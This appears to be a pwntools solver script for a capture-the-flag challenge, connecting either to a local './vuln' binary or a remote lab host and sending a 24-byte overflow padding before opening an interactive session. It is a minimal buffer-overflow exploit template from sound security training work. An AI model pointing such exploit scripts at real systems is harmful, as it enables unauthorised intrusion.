from pwn import *
import argparse
import os

# ==========================================
# CONFIGURATION
# ==========================================

# File executable target

HOST = "chatelaine.cylabacademy.net"
PORT = 48924

exe = "./vuln" 
elf = ELF(exe)
context.binary = elf
context.arch = elf.arch
context.log_level = "info"

# ==========================================
# ARGUMENT PARSER
# ==========================================

parser = argparse.ArgumentParser(
    description="Pwntools Solver"
)

parser.add_argument(
    "mode",
    choices=["local", "remote"],
    help="Execution mode"
)

args = parser.parse_args()

# ==========================================
# CONNECTION
# ==========================================

def start():

    if args.mode == "local":

        log.info("Starting local process")

        return process(exe)

    elif args.mode == "remote":

        log.info(f"Connecting to {HOST}:{PORT}")

        return remote(HOST, PORT)


# ==========================================
# EXPLOIT / SOLVER
# ==========================================

def exploit(io):
    
    offset = 24 # buff + saved 8
    payload = b"A" * 24
    
    io.sendline(payload)
    
    res = io.recv(timeout=10)
    
    print(res)


# ==========================================
# MAIN
# ==========================================

def main():

    io = start()

    exploit(io)
    
    io.interactive()


if __name__ == "__main__":
    main()
